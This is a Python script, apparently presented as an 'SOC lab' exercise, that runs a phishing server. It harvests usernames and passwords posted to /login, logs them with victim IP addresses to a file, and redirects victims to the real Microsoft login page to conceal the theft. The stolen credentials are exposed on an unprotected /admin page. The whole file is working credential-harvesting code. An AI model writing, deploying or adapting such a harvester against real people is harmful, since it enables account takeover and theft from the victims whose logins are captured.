from http.server import SimpleHTTPRequestHandler, HTTPServer
import urllib.parse
import os

class SOCExamHandler(SimpleHTTPRequestHandler):
    # Handle the credential capture
    def do_POST(self):
        if self.path == '/login':
            content_length = int(self.headers['Content-Length'])
            post_data = self.rfile.read(content_length).decode('utf-8')
            params = urllib.parse.parse_qs(post_data)
            
            user = params.get('username', [''])[0]
            pw = params.get('password', [''])[0]
            
            # Save credentials to a file
            with open("captured_creds.txt", "a") as f:
                f.write(f"User: {user} | Pass: {pw} | IP: {self.client_address[0]}\n")
            
            # Redirect to the real Microsoft to hide tracks
            self.send_response(302)
            self.send_header('Location', 'https://login.microsoftonline.com')
            self.end_headers()

    # Create the /admin route to view credentials
    def do_GET(self):
        if self.path == '/admin':
            self.send_response(200)
            self.send_header('Content-type', 'text/plain')
            self.end_headers()
            if os.path.exists("captured_creds.txt"):
                with open("captured_creds.txt", "rb") as f:
                    self.wfile.write(f.read())
            else:
                self.wfile.write(b"No credentials captured yet.")
        else:
            return SimpleHTTPRequestHandler.do_GET(self)

if __name__ == '__main__':
    server_address = ('', 1717)
    httpd = HTTPServer(server_address, SOCExamHandler)
    print("SOC Lab Server Running on port 1717...")
    print("Access login at: http://localhost:1717")
    print("Access captured data at: http://localhost:1717/admin")
    httpd.serve_forever()
